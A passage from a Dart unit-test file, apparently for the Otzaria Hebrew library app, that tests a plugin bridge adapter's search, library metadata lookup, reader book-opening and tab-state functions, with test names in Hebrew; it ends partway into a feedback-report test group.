            'query': 'בראשית',
            'mode': 'advanced',
            'distance': 3,
            'proximityScope': 'sameParagraph',
            'order': 'catalogue',
            'grouping': 'sameSection',
            'wordMatchMode': 'mostWords',
            'limit': 10,
            'offset': 5,
            'includeBookCounts': true,
            '__streamId': 'test_search_1',
          },
          eventSink: (topic, payload) async {
            expect(topic, '__otzaria.search.query.chunk');
            chunks.add(payload['chunk'] as Map<String, dynamic>);
          },
        ) as Map<String, dynamic>;

        expect(stub.captured!['limit'], 10);
        expect(stub.captured!['offset'], 5);
        expect(stub.captured!['order'], ResultsOrder.catalogue);
        expect(stub.captured!['searchMode'], SearchMode.advanced);
        expect(stub.captured!['distance'], 3);
        expect(stub.captured!['scope'], SearchScope.sameParagraph);
        expect(stub.captured!['grouping'], ResultGrouping.sameSection);
        expect(stub.captured!['wordMatchMode'], WordMatchMode.mostWords);
        expect(stub.streamWithCountsCalls, 1);
        expect(stub.pageCalls, 0);

        expect(completion['completed'], isTrue);
        expect(chunks, hasLength(2));
        expect(chunks.first['total'], 812);
        expect(chunks.first['truncated'], isFalse);
        final hit = (chunks.last['results'] as List).single as Map;
        expect(hit['id'], 10);
        expect(hit['type'], 'text');
        expect(hit['index'], 12);
        expect(hit['textStatus'], 'ok');
        expect(hit['reference'], 'בראשית, פרק א');
        expect((chunks.first['bookCounts'] as List).single, {
          'id': 10,
          'type': 'text',
          'bookId': 'בראשית',
          'bookUid': 'id:10',
          'source': 'library',
          'title': 'בראשית',
          'count': 812,
        });
      },
      skip: engineReady ? false : searchEngineSkipReason,
    );

    test(
      'search.query בלי היקף מחפש בכל הספרייה',
      () async {
        final stub = _StubSearchRepository()
          ..updates = [const SearchStreamUpdate(results: [], truncated: false)];
        final adapter = buildAdapter(
          books: [TextBook(id: 10, title: 'בראשית')],
          searchRepository: stub,
        );

        final chunks = <Map<String, dynamic>>[];
        await adapter.execute(
          'search',
          'query',
          {'query': 'בראשית', '__streamId': 'test_search_2'},
          eventSink: (topic, payload) async {
            chunks.add(payload['chunk'] as Map<String, dynamic>);
          },
        );

        expect(stub.captured!['facets'], ['/']);
        expect(stub.pageCalls, 0);
        expect(stub.streamWithCountsCalls, 1);
        expect(chunks.single['facets'], ['/']);
        expect(chunks.single['total'], isNull);
      },
      skip: engineReady ? false : searchEngineSkipReason,
    );

    test(
      'search.query עם regex: true מעביר את /…/ למנוע בלי ניקוי (issue #5516)',
      () async {
        final stub = _StubSearchRepository()
          ..updates = [const SearchStreamUpdate(results: [], truncated: false)];
        final adapter = buildAdapter(
          books: [TextBook(id: 10, title: 'בראשית')],
          searchRepository: stub,
        );
        Future<Object?> run(Map<String, dynamic> args) => adapter.execute(
          'search',
          'query',
          args,
          eventSink: (topic, payload) async {},
        );

        await run({
          'query': '/מש.ה/',
          'regex': true,
          '__streamId': 'test_search_regex',
        });
        expect(stub.captured!['query'], '/מש.ה/');

        await run({'query': '/מש.ה/', '__streamId': 'test_search_plain'});
        expect(stub.captured!['query'], isNot('/מש.ה/'));
        expect(stub.streamWithCountsCalls, 2);
      },
      skip: engineReady ? false : searchEngineSkipReason,
    );

    test(
      'search.query עם regex מדווח רק ספירה סופית',
      () async {
        final stub = _StubSearchRepository()
          ..updates = [
            SearchSnapshotUpdate(
              'snapshot',
              const SearchCountProgress(foundSoFar: 1, truncated: false),
            ),
            SearchStreamUpdate(
              results: [
                SearchResult(
                  title: 'בראשית',
                  reference: 'בראשית, פרק א',
                  text: 'שמע בני ישראל',
                  id: BigInt.one,
                  segment: BigInt.from(12),
                  isPdf: false,
                  filePath: 'id:10',
                  mergedCount: 1,
                  merged: const <MergedSibling>[],
                  textStatus: TextStatus.ok,
                  continuesToNextLine: false,
                ),
              ],
              truncated: false,
            ),
            const SearchStreamUpdate(
              totalCount: 3,
              results: [],
              truncated: false,
            ),
          ];
        final adapter = buildAdapter(
          books: [TextBook(id: 10, title: 'בראשית')],
          searchRepository: stub,
        );
        final chunks = <Map<String, dynamic>>[];
        await adapter.execute(
          'search',
          'query',
          {
            'query': r'/שמע \S+ ישראל/',
            'regex': true,
            '__streamId': 'regex_count',
          },
          eventSink: (topic, payload) async {
            chunks.add(payload['chunk'] as Map<String, dynamic>);
          },
        );

        expect(chunks.map((chunk) => chunk['total']), [null, 3]);
        expect(chunks.first['results'], hasLength(1));
        expect(stub.cancelledSearchIds, isEmpty);
      },
      skip: engineReady ? false : searchEngineSkipReason,
    );

    test(
      'search.query עם regex מעביר ביטול למנוע',
      () async {
        final listening = Completer<void>();
        final controller = StreamController<SearchStreamUpdate>(
          onListen: listening.complete,
        );
        addTearDown(controller.close);
        final stub = _StubSearchRepository()
          ..streamOverride = controller.stream;
        final adapter = buildAdapter(
          books: [TextBook(id: 10, title: 'בראשית')],
          searchRepository: stub,
        );
        final search = adapter.execute('search', 'query', {
          'query': '/מש.ה/',
          'regex': true,
          '__streamId': 'regex_cancel',
        }, eventSink: (topic, payload) async {});
        await listening.future;
        final id = stub.captured!['cancelRequestId'];
        expect(id, isA<int>());

        await adapter.execute('search', 'query', {
          '__cancelStreamId': 'regex_cancel',
        });
        expect(await search, containsPair('cancelled', true));
        expect(stub.cancelledSearchIds, [id]);
      },
      skip: engineReady ? false : searchEngineSkipReason,
    );

    test(
      'search.query מחזיר invalid_params על רג׳קס שהמנוע דחה',
      () async {
        final stub = _StubSearchRepository()
          ..streamOverride = Stream.error(
            Exception('invalid user regex: syntax'),
          );
        final adapter = buildAdapter(
          books: [TextBook(id: 10, title: 'בראשית')],
          searchRepository: stub,
        );
        await expectLater(
          adapter.execute('search', 'query', {
            'query': '/מש.ה/',
            'regex': true,
            '__streamId': 'regex_invalid',
          }, eventSink: (topic, payload) async {}),
          throwsA(
            isA<Exception>().having(
              (error) => error.toString(),
              'message',
              contains('error.invalid_params'),
            ),
          ),
        );
      },
      skip: engineReady ? false : searchEngineSkipReason,
    );

    for (final identity in [
      {'id': 10},
      {'bookUid': 'id:10'},
      {
        'bookUid': ' id:10 ',
        'id': 99,
        'bookId': 'שמות',
        'title': 'שמות',
        'type': 'pdf',
        'source': 'user',
      },
    ]) {
      test(
        'search.query מצמצם את ההיקף לספר שנשלח: $identity',
        () async {
          final stub = _StubSearchRepository()
            ..updates = [
              const SearchStreamUpdate(results: [], truncated: false),
            ];
          final adapter = buildAdapter(
            books: [TextBook(id: 10, title: 'בראשית', topics: 'תנך, תורה')],
            searchRepository: stub,
          );

          await adapter.execute('search', 'query', {
            'query': 'בראשית',
            '__streamId': 'test_search_3',
            'books': [
              identity,
            ],
          }, eventSink: (topic, payload) async {});

          expect(
            (stub.captured!['facets'] as List).single,
            startsWith('/תנך/תורה/'),
          );
        },
        skip: engineReady ? false : searchEngineSkipReason,
      );
    }

    test('search.query דורש תעבורת stream פנימית', () async {
      final adapter = buildAdapter(books: [TextBook(id: 10, title: 'בראשית')]);

      await expectLater(
        () => adapter.execute('search', 'query', {'query': 'בראשית'}),
        throwsA(
          isA<Exception>().having(
            (error) => error.toString(),
            'message',
            contains('stream id'),
          ),
        ),
      );
    });

    test(
      'ביטול בזמן אתחול החיפוש נצרך לפני רישום ה-stream הפעיל',
      () async {
        final stub = _StubSearchRepository();
        final adapter = buildAdapter(
          books: [TextBook(id: 10, title: 'בראשית')],
          searchRepository: stub,
        );
        final search = adapter.execute('search', 'query', {
          'query': 'בראשית',
          '__streamId': 'cancel_during_startup_1',
        }, eventSink: (topic, payload) async {});

        await adapter.execute('search', 'query', {
          '__cancelStreamId': 'cancel_during_startup_1',
        });
        final completion = await search as Map<String, dynamic>;

        expect(completion['cancelled'], isTrue);
      },
      skip: engineReady ? false : searchEngineSkipReason,
    );

    test(
      'עצירת האיטרטור מבטלת את stream החיפוש הפעיל',
      () async {
        final controller = StreamController<SearchStreamUpdate>();
        final stub = _StubSearchRepository()
          ..streamOverride = controller.stream;
        final adapter = buildAdapter(
          books: [TextBook(id: 10, title: 'בראשית')],
          searchRepository: stub,
        );
        final search = adapter.execute('search', 'query', {
          'query': 'בראשית',
          '__streamId': 'cancel_search_1',
        }, eventSink: (topic, payload) async {});
        while (stub.streamWithCountsCalls == 0) {
          await Future<void>.delayed(Duration.zero);
        }

        final cancellation = await adapter.execute('search', 'query', {
          '__cancelStreamId': 'cancel_search_1',
        }) as Map<String, dynamic>;
        final completion = await search as Map<String, dynamic>;

        expect(cancellation['cancelled'], isTrue);
        expect(completion['cancelled'], isTrue);
        await controller.close();
      },
      skip: engineReady ? false : searchEngineSkipReason,
    );

    test('search.getOptions מחזיר את הערכים החוקיים', () async {
      final adapter = buildAdapter(books: [TextBook(id: 10, title: 'בראשית')]);

      final options = await adapter.execute(
        'search',
        'getOptions',
        {},
      ) as Map<String, dynamic>;

      expect(options['modes'], containsAll(['exact', 'advanced', 'fuzzy']));
      expect(options['eras'], contains('ראשונים'));
    });

    // --- library.findBooks ---

    test('library.findBooks מחזיר id ו-type לכל תוצאה', () async {
      final adapter = buildAdapter(
        books: [
          TextBook(id: 10, title: 'בראשית'),
          PdfBook(id: 20, title: 'ספר PDF', path: '/tmp/a.pdf'),
        ],
      );

      final results = await adapter.execute('library', 'findBooks', {}) as List;

      final text = results.firstWhere((r) => r['bookId'] == 'בראשית') as Map;
      expect(text['id'], 10);
      expect(text['type'], 'text');

      final pdf = results.firstWhere((r) => r['bookId'] == 'ספר PDF') as Map;
      expect(pdf['id'], 20);
      expect(pdf['type'], 'pdf');
    });

    // --- library.getBookMetadata ---

    test('library.getBookMetadata תומך בחיפוש לפי id בלבד', () async {
      final adapter = buildAdapter(books: [TextBook(id: 42, title: 'שמות')]);

      final result = await adapter.execute('library', 'getBookMetadata', {
        'id': 42,
      }) as Map;

      expect(result['bookId'], 'שמות');
      expect(result['id'], 42);
      expect(result['type'], 'text');
    });

    test('library.getBookMetadata: id נכון + שם שגוי → null', () async {
      final adapter = buildAdapter(books: [TextBook(id: 42, title: 'שמות')]);

      final result = await adapter.execute('library', 'getBookMetadata', {
        'id': 42,
        'bookId': 'שם_שגוי',
      });

      expect(result, isNull);
    });

    test('library.getBookMetadata: שם נכון + id שגוי → null', () async {
      final adapter = buildAdapter(books: [TextBook(id: 42, title: 'שמות')]);

      final result = await adapter.execute('library', 'getBookMetadata', {
        'bookId': 'שמות',
        'id': 99,
      });

      expect(result, isNull);
    });

    test('library.getBookMetadata: type שגוי → null', () async {
      final adapter = buildAdapter(books: [TextBook(id: 42, title: 'שמות')]);

      final result = await adapter.execute('library', 'getBookMetadata', {
        'bookId': 'שמות',
        'type': 'pdf',
      });

      expect(result, isNull);
    });

    test(
      'library.getBookMetadata: קריאה ישנה עם bookId בלבד ממשיכה לעבוד',
      () async {
        final adapter = buildAdapter(books: [TextBook(id: 42, title: 'שמות')]);

        final result = await adapter.execute('library', 'getBookMetadata', {
          'bookId': 'שמות',
        }) as Map;

        expect(result['bookId'], 'שמות');
        expect(result['id'], 42);
      },
    );

    test('library.resolveBooks פותר זהויות באצווה ומחזיר קטגוריה', () async {
      final adapter = buildAdapter(
        books: [TextBook(id: 42, title: 'שמות', categoryPath: 'תנך, תורה')],
      );

      final result = await adapter.execute('library', 'resolveBooks', {
        'items': [
          {'id': 42, 'source': 'library'},
          {'id': 999, 'source': 'library'},
        ],
      }) as List;

      expect(result.first, containsPair('categoryPath', '/תנך/תורה'));
      expect(result.last, isNull);
    });

    // --- reader.openBook ---
    test(
      'native escape preserves source, position and global default while overriding only the matching book',
      () async {
        final registry = PluginTextReaderRegistry.instance;
        final selected = _buildInstalledPlugin(
          permissions: PluginTextReaderRegistry.requiredPermissions.toList(),
        );
        await registry.select(selected, true);
        addTearDown(() => registry.select(selected, false));
        final book = TextBook(
          id: 10,
          title: 'בראשית',
          source: BookSource.attached('test-library'),
        );
        final bound = TextBookTab(book: book, index: 3);
        final official = TextBookTab(
          book: TextBook(id: 10, title: 'בראשית'),
          index: 2,
        );
        addTearDown(bound.dispose);
        addTearDown(official.dispose);
        final coordinator = _RecordingReaderCoordinator(_StubTabsBloc());
        final adapter = buildAdapter(
          books: [book, official.book],
          tabs: [bound, official],
          readerCoordinator: coordinator,
        );
        final result = await adapter.execute('reader', 'openBook', {
          'bookUid': PluginBookIdentity.uidOf(book),
          'index': 42,
          'reader': 'native',
        });
        expect(result, true);
        expect(coordinator.navigate, true);
        final opened = coordinator.opened as TextBookTab;
        addTearDown(opened.dispose);
        expect(opened.book.source, BookSource.attached('test-library'));
        expect(opened.index, 42);
        expect(registry.usesPlugin(opened), false);
        expect(registry.usesPlugin(bound), false);
        expect(registry.usesPlugin(official), true);
        expect(registry.selectedPluginId, selected.pluginId);
      },
    );

    test(
      'reader: plugin ממקד חלונית מזוהה מבין עותקים של אותו ספר',
      () async {
        final registry = PluginTextReaderRegistry.instance;
        final selected = _buildInstalledPlugin(
          permissions: PluginTextReaderRegistry.requiredPermissions.toList(),
        );
        await registry.select(selected, true);
        addTearDown(() => registry.select(selected, false));
        const setting = SettingsRepository.keyOpenBooksInNewTab;
        final previous = Settings.getValue<bool>(setting) ?? false;
        await Settings.setValue(setting, true);
        addTearDown(() => Settings.setValue(setting, previous));

        final book = TextBook(
          id: 10,
          title: 'בראשית',
          source: BookSource.attached('test-library'),
        );
        final first = TextBookTab(book: book, index: 3);
        final target = TextBookTab(book: book, index: 5);
        final official = TextBookTab(
          book: TextBook(id: 10, title: 'בראשית'),
          index: 2,
        );
        final split = CombinedTab(rightTab: official, leftTab: target);
        final bloc = TabsBloc(
          repository: _ReaderTabsRepository(),
          disposeDelay: Duration.zero,
        );
        addTearDown(bloc.close);
        final navigation = _ReaderNavigationBloc();
        final adapter = buildAdapter(
          books: [book, official.book],
          readerTabsBloc: bloc,
          readerCoordinator: BookOpenCoordinator(
            tabsBloc: bloc,
            historyBloc: _ReaderHistoryBloc(),
            navigationBloc: navigation,
          ),
        );
        final installed = bloc.stream.first;
        bloc.add(ReplaceAllTabs([first, split], 1, activePane: 'left'));
        await installed;
        for (final tab in [first, target, official]) {
          registry.useNative(tab);
        }
        final state =
            await adapter.execute('reader', 'getCurrentState', {}) as Map;
        final args = {
          'bookUid': state['bookUid'],
          'index': 42,
          'reader': 'plugin',
        };
        final tabId = state['currentTabId'];
        expect(tabId, isA<String>());
        expect(args['bookUid'], PluginBookIdentity.uidOf(book));

        final firstFocused = bloc.stream.first;
        bloc.add(const SetCurrentTab(0));
        expect((await firstFocused).activePane, same(first));
        final focused = bloc.stream.first;
        expect(
          await adapter.execute('reader', 'openBook', {
            ...args,
            'tabId': tabId,
            'openInSidePane': true,
          }),
          isTrue,
        );
        final afterSwitch = await focused;
        expect(afterSwitch.tabs, orderedEquals([first, split]));
        expect(afterSwitch.activePane, same(target));
        expect(target.index, 42);
        expect(first.index, 3);
        expect(official.index, 2);
        expect(registry.usesPlugin(target), true);
        expect(registry.usesPlugin(first), false);
        expect(registry.usesPlugin(official), false);

        registry.useNative(target);
        final legacyFocus = bloc.stream.first;
        expect(
          await adapter.execute('reader', 'openBook', {...args, 'index': 0}),
          isTrue,
        );
        expect((await legacyFocus).activePane, same(target));
        expect(target.index, 0);
        expect(first.index, 3);
        expect(registry.usesPlugin(target), true);
        expect(registry.usesPlugin(first), false);

        final officialFocused = bloc.stream.first;
        bloc.add(SetCurrentTab(1, pane: official));
        expect((await officialFocused).activePane, same(official));
        registry.useNative(target);
        expect(await adapter.execute('reader', 'openBook', args), isFalse);
        expect(bloc.state.activePane, same(official));
        expect(registry.usesPlugin(target), false);
      },
    );

    test(
      'reader: plugin דוחה זהות ספר שגויה, מזהה סגור ותוסף שאינו הקורא הפעיל',
      () async {
        final registry = PluginTextReaderRegistry.instance;
        final selected = _buildInstalledPlugin(
          permissions: PluginTextReaderRegistry.requiredPermissions.toList(),
        );
        await registry.select(selected, true);
        addTearDown(() => registry.select(selected, false));
        final book = TextBook(id: 10, title: 'בראשית');
        final attached = TextBook(
          id: 10,
          title: 'בראשית',
          source: BookSource.attached('test-library'),
        );
        final first = TextBookTab(book: book, index: 3);
        final target = TextBookTab(book: book, index: 4);
        addTearDown(first.dispose);
        addTearDown(target.dispose);
        final adapter = buildAdapter(
          books: [book, attached],
          tabs: [first, target],
        );
        final state =
            await adapter.execute('reader', 'getCurrentState', {}) as Map;
        final openTabs = state['openTabs'] as List;
        final tabId = (openTabs[1] as Map)['tabId'];
        expect(tabId, isA<String>());
        final args = {
          'bookUid': PluginBookIdentity.uidOf(book),
          'index': 42,
          'reader': 'plugin',
          'tabId': tabId,
        };
        registry.useNative(first);
        registry.useNative(target);
        expect(
          await adapter.execute('reader', 'openBook', {
            ...args,
            'bookUid': PluginBookIdentity.uidOf(attached),
          }),
          isFalse,
        );
        expect(
          await adapter.execute('reader', 'openBook', {
            ...args,
            'bookId': 'שמות',
          }),
          isFalse,
        );
        final other = _buildInstalledPlugin(
          permissions: PluginTextReaderRegistry.requiredPermissions.toList(),
          pluginId: 'other.reader',
        );
        await registry.select(other, true);
        addTearDown(() => registry.select(other, false));
        registry.useNative(target);
        await expectLater(
          adapter.execute('reader', 'openBook', args),
          throwsA(
            isA<Exception>().having(
              (e) => e.toString(),
              'message',
              contains('error.forbidden'),
            ),
          ),
        );
        expect(registry.usesPlugin(target), false);

        await registry.select(selected, true);
        registry.useNative(first);
        tabsBloc.currentState = TabsState(tabs: [first], currentTabIndex: 0);
        expect(await adapter.execute('reader', 'openBook', args), isFalse);
        expect(first.index, 3);
        expect(target.index, 4);
        expect(registry.usesPlugin(first), false);
        verifyZeroInteractions(mockCoordinator);
      },
    );

    test('reader.openBook פותח לפי id בלבד', () async {
      final book = TextBook(id: 5, title: 'ויקרא');
      final adapter = buildAdapter(books: [book]);

      final result = await adapter.execute('reader', 'openBook', {
        'id': 5,
        'index': 0,
      });

      expect(result, isTrue);
      verify(
        mockCoordinator.openBook(book, 0, '', ignoreHistory: true),
      ).called(1);
    });

    test('reader.openBook: id נכון + שם שגוי → false, לא פותח', () async {
      final book = TextBook(id: 5, title: 'ויקרא');
      final adapter = buildAdapter(books: [book]);

      final result = await adapter.execute('reader', 'openBook', {
        'id': 5,
        'bookId': 'שם_שגוי',
      });

      expect(result, isFalse);
      verifyZeroInteractions(mockCoordinator);
    });

    test('reader.openBook: שם נכון + id שגוי → false, לא פותח', () async {
      final book = TextBook(id: 5, title: 'ויקרא');
      final adapter = buildAdapter(books: [book]);

      final result = await adapter.execute('reader', 'openBook', {
        'bookId': 'ויקרא',
        'id': 999,
      });

      expect(result, isFalse);
      verifyZeroInteractions(mockCoordinator);
    });

    test('reader.openBook: type שגוי → false, לא פותח', () async {
      final book = TextBook(id: 5, title: 'ויקרא');
      final adapter = buildAdapter(books: [book]);

      final result = await adapter.execute('reader', 'openBook', {
        'bookId': 'ויקרא',
        'type': 'pdf',
      });

      expect(result, isFalse);
      verifyZeroInteractions(mockCoordinator);
    });

    test('reader.openBook: קריאה ישנה עם bookId בלבד ממשיכה לעבוד', () async {
      final book = TextBook(id: 5, title: 'ויקרא');
      final adapter = buildAdapter(books: [book]);

      final result = await adapter.execute('reader', 'openBook', {
        'bookId': 'ויקרא',
      });

      expect(result, isTrue);
      verify(
        mockCoordinator.openBook(book, 0, '', ignoreHistory: true),
      ).called(1);
    });

    test('reader.openBook: id + bookId + type תואמים — פותח בהצלחה', () async {
      final book = TextBook(id: 5, title: 'ויקרא');
      final adapter = buildAdapter(books: [book]);

      final result = await adapter.execute('reader', 'openBook', {
        'id': 5,
        'bookId': 'ויקרא',
        'type': 'text',
      });

      expect(result, isTrue);
      verify(
        mockCoordinator.openBook(book, 0, '', ignoreHistory: true),
      ).called(1);
    });

    test(
      'reader.openBook מעביר markText ו-markSection לפותח, כמו קישור otzaria://',
      () async {
        final book = TextBook(id: 5, title: 'ויקרא');
        final adapter = buildAdapter(books: [book]);

        final result = await adapter.execute('reader', 'openBook', {
          'id': 5,
          'index': 7,
          'markText': '  ויקרא אל משה  ',
          'markSection': true,
        });

        expect(result, isTrue);
        verify(
          mockCoordinator.openBook(
            book,
            7,
            '',
            ignoreHistory: true,
            markSection: true,
            markText: 'ויקרא אל משה',
          ),
        ).called(1);
      },
    );

    test(
      'reader.openBook: הדגשה מבטלת את searchQuery, כמו m/mark מול q בקישור',
      () async {
        final book = TextBook(id: 5, title: 'ויקרא');
        final adapter = buildAdapter(books: [book]);

        await adapter.execute('reader', 'openBook', {
          'id': 5,
          'index': 7,
          'searchQuery': 'משה',
          'markText': 'ויקרא',
        });
        await adapter.execute('reader', 'openBook', {
          'id': 5,
          'index': 8,
          'searchQuery': 'משה',
          'markSection': true,
        });

        verify(
          mockCoordinator.openBook(
            book,
            7,
            '',
            ignoreHistory: true,
            markText: 'ויקרא',
          ),
        ).called(1);
        verify(
          mockCoordinator.openBook(
            book,
            8,
            '',
            ignoreHistory: true,
            markSection: true,
          ),
        ).called(1);
      },
    );

    test('reader.openBook: markText ריק או רווחים בלבד — בלי הדגשה', () async {
      final book = TextBook(id: 5, title: 'ויקרא');
      final adapter = buildAdapter(books: [book]);

      final result = await adapter.execute('reader', 'openBook', {
        'id': 5,
        'index': 3,
        'markText': '   ',
      });

      expect(result, isTrue);
      verify(
        mockCoordinator.openBook(book, 3, '', ignoreHistory: true),
      ).called(1);
    });

    test('reader.openBook: markText או markSection מסוג שגוי נדחים', () async {
      final book = TextBook(id: 5, title: 'ויקרא');
      final adapter = buildAdapter(books: [book]);

      await expectLater(
        adapter.execute('reader', 'openBook', {'id': 5, 'markText': 42}),
        throwsA(predicate((e) => '$e'.contains('error.invalid_params'))),
      );
      await expectLater(
        adapter.execute('reader', 'openBook', {'id': 5, 'markSection': 'yes'}),
        throwsA(predicate((e) => '$e'.contains('error.invalid_params'))),
      );
      verifyZeroInteractions(mockCoordinator);
    });

    // --- reader.getCurrentState ---

    test('reader.getCurrentState מחזיר id ו-type לכל טאב', () async {
      final textTab = TextBookTab(
        book: TextBook(id: 100, title: 'בראשית'),
        index: 5,
      )..currentTitle.value = 'פרק א';
      final pdfTab = PdfBookTab(
        book: PdfBook(id: 200, title: 'ספר PDF', path: '/tmp/b.pdf'),
        pageNumber: 3,
      )..currentTitle.value = 'עמוד 3';

      final adapter = buildAdapter(
        books: [],
        tabs: [textTab, pdfTab],
        currentTabIndex: 0,
      );

      final result = await adapter.execute(
        'reader',
        'getCurrentState',
        {},
      ) as Map<String, dynamic>;

      final openTabs = result['openTabs'] as List;
      final textEntry = openTabs[0] as Map;
      expect(textEntry['id'], 100);
      expect(textEntry['type'], 'text');
      expect(textEntry['bookId'], 'בראשית');

      final pdfEntry = openTabs[1] as Map;
      expect(pdfEntry['id'], 200);
      expect(pdfEntry['type'], 'pdf');
      expect(pdfEntry['bookId'], 'ספר PDF');

      // ספר פעיל
      expect(result['currentId'], 100);
      expect(result['currentType'], 'text');
    });

    test('reader.getCurrentRef מחזיר currentId ו-currentType', () async {
      final tab = PdfBookTab(
        book: PdfBook(id: 77, title: 'תנ"ך', path: '/tmp/c.pdf'),
        pageNumber: 10,
      )..currentTitle.value = 'עמוד 10';

      final adapter = buildAdapter(books: [], tabs: [tab], currentTabIndex: 0);

      final result = await adapter.execute(
        'reader',
        'getCurrentRef',
        {},
      ) as Map<String, dynamic>;

      expect(result['currentId'], 77);
      expect(result['currentType'], 'pdf');
    });

    // --- שני ספרים בעלי אותו שם ---

    test('שני ספרים בעלי אותו שם — signature שונה בגלל id שונה', () {
      final snap1 = ReaderLocationSnapshot(
        currentBook: 'ספר',
        currentBookId: 'ספר',
        currentId: 1,
        currentType: 'text',
        currentIndex: 0,
        currentRef: 'פרק א',
      );
      final snap2 = ReaderLocationSnapshot(
        currentBook: 'ספר',
        currentBookId: 'ספר',
        currentId: 2,
        currentType: 'text',
        currentIndex: 0,
        currentRef: 'פרק א',
      );

      expect(snap1.signature(), isNot(snap2.signature()));
    });

    test(
      'library.getBookMetadata: שני ספרים בעלי אותו שם — מחזיר את הנכון',
      () async {
        final text = TextBook(id: 1, title: 'ספר');
        final pdf = PdfBook(id: 2, title: 'ספר', path: '/tmp/d.pdf');
        final adapter = buildAdapter(books: [text, pdf]);

        final resultPdf = await adapter.execute('library', 'getBookMetadata', {
          'bookId': 'ספר',
          'type': 'pdf',
        }) as Map;
        expect(resultPdf['id'], 2);
        expect(resultPdf['type'], 'pdf');

        final resultText = await adapter.execute('library', 'getBookMetadata', {
          'bookId': 'ספר',
          'type': 'text',
        }) as Map;
        expect(resultText['id'], 1);
        expect(resultText['type'], 'text');
      },
    );

    test('_pluginBookType — כל סוגי הספרים', () async {
      final adapter = buildAdapter(
        books: [
          TextBook(id: 1, title: 'טקסט'),
          PdfBook(id: 2, title: 'PDF', path: '/tmp/a.pdf'),
          DocxBook(id: 3, title: 'Docx', path: '/tmp/b.docx'),
          EpubBook(id: 4, title: 'Epub', path: '/tmp/c.epub'),
          ExternalLibraryBook(id: 5, title: 'External', link: 'https://x'),
        ],
      );

      final results = await adapter.execute('library', 'findBooks', {}) as List;

      expect(results.firstWhere((r) => r['bookId'] == 'טקסט')['type'], 'text');
      expect(results.firstWhere((r) => r['bookId'] == 'PDF')['type'], 'pdf');
      expect(results.firstWhere((r) => r['bookId'] == 'Docx')['type'], 'docx');
      expect(results.firstWhere((r) => r['bookId'] == 'Epub')['type'], 'epub');
      expect(
        results.firstWhere((r) => r['bookId'] == 'External')['type'],
        'external',
      );
    });

    test('getCurrentState: SearchingTab → id/type = null', () async {
      final searchTab = SearchingTab('חיפוש', 'בראשית');
      final adapter = buildAdapter(
        books: [],
        tabs: [searchTab],
        currentTabIndex: 0,
      );

      final result = await adapter.execute(
        'reader',
        'getCurrentState',
        {},
      ) as Map<String, dynamic>;

      final openTabs = result['openTabs'] as List;
      expect(openTabs[0]['id'], isNull);
      expect(openTabs[0]['type'], isNull);

      expect(result['currentId'], isNull);
      expect(result['currentType'], isNull);
    });

    test('search.fullText מחזיר את מצב הטקסט של כל תוצאה', () async {
      SearchResult hit(int i, String text, TextStatus status) => SearchResult(
        title: 'ספר $i',
        reference: 'פרק $i',
        text: text,
        id: BigInt.from(i),
        segment: BigInt.from(i),
        isPdf: false,
        filePath: 'id:$i',
        mergedCount: 1,
        merged: const <MergedSibling>[],
        textStatus: status,
        continuesToNextLine: false,
      );
      final stub = _StubSearchRepository()
        ..fullTextResults = [
          hit(1, 'שורה', TextStatus.ok),
          hit(2, 'שורה חדשה', TextStatus.stale),
          hit(3, '', TextStatus.unavailable),
        ];
      final adapter = buildAdapter(books: const [], searchRepository: stub);

      final results = await adapter.execute('search', 'fullText', {
        'query': 'שורה',
      }) as List;

      expect(
        [for (final result in results) (result as Map)['textStatus']],
        ['ok', 'stale', 'unavailable'],
      );
      expect((results.last as Map)['text'], '');
    });

    test('search.fullText שומר על הגנה וזהות מקור בכותרות זהות', () async {
      final official = TextBook(id: 10, title: 'כותרת זהה');
      final attached = TextBook(
        id: 10,
        title: official.title,
        source: BookSource.attached('protected'),
      );
      SearchResult hit(String key) => SearchResult(
        title: official.title,
        reference: 'פרק',
        text: 'קטע מהספר',
        id: BigInt.one,
        segment: BigInt.zero,
        isPdf: false,
        filePath: key,
        mergedCount: 1,
        merged: const [],
        textStatus: TextStatus.ok,
        continuesToNextLine: false,
      );
      final stub = _StubSearchRepository()
        ..fullTextResults = [hit('id:10'), hit('db:protected:10')];
      final checked = <Book>[];
      final adapter = buildAdapter(
        books: [official, attached],
        searchRepository: stub,
        bookProtectionResolver: (book) async {
          checked.add(book);
          return book.source == attached.source
              ? const BookProtection(level: 2)
              : BookProtection.none;
        },
      );
      addTearDown(adapter.dispose);
      final results = await adapter.execute('search', 'fullText', {
        'query': 'קטע',
      }) as List;
      expect(results[0]['text'], 'קטע מהספר');
      expect(results[0].containsKey('error'), isFalse);
      expect(results[1]['text'], '');
      expect(results[1]['error'], 'forbidden');
      expect(checked, [same(official), same(attached)]);
    });
  });

  group('PluginBridgeAdapter feedback.report', () {
    PluginBridgeDependencies buildDeps({
      required Future<bool> Function(String title, String content) onConfirm,
      Future<String?> Function(String initialEmail)? onSenderConfirm,
      Future<({String email, List<AppReportImage> images})?> Function()?
      onImagesConfirm,
    }) {
      return PluginBridgeDependencies(
        historyBloc: _MockHistoryBloc(),
        tabsBloc: _StubTabsBloc(),
        navigationBloc: _MockNavigationBloc(),
        calendarCubit: _StubCalendarCubit(
          _buildCalendarState(DateTime(2026, 1, 1), inIsrael: true),
        ),
        workspaceBloc: _MockWorkspaceBloc(),
        searchRepository: _MockSearchRepository(),
        personalNotesRepository: _MockPersonalNotesRepository(),
        bookOpenCoordinator: _MockBookOpenCoordinator(),
        themePayloadBuilder: () => <String, dynamic>{},
        showConfirmDialog: ({required title, required content}) =>
            onConfirm(title, content),
        showReportSenderWithImagesDialog: onImagesConfirm == null
            ? null
            : ({
                required title,
                required content,
                required initialEmail,
                required emailRequired,
              }) => onImagesConfirm(),
        showReportSenderDialog: onSenderConfirm == null
            ? null
            : ({
                required title,
                required content,
                required initialEmail,
                required emailRequired,
              }) => onSenderConfirm(initialEmail),
        showWarningDialog: ({
          required title,
          required content,
          required subtitle,
        }) async => true,
      );
    }

    PluginBridgeAdapter buildAdapter({
      required Future<bool> Function(String title, String content) onConfirm,
      required http.Client client,
      _InMemoryPluginReportQueue? queue,
      Future<String?> Function(String initialEmail)? onSenderConfirm,
      Future<({String email, List<AppReportImage> images})?> Function()?
      onImagesConfirm,
    }) {
      return PluginBridgeAdapter(
        _buildInstalledPlugin(),
        dependencies: buildDeps(
          onConfirm: onConfirm,
          onSenderConfirm: onSenderConfirm,
          onImagesConfirm: onImagesConfirm,
        ),
        pluginRepository: _StubPluginRegistryRepository(),
        reportService: PluginReportService(
          client: client,
          reportStore: (queue ?? _InMemoryPluginReportQueue()).store,
        ),
      );
    }

    setUp(() async {
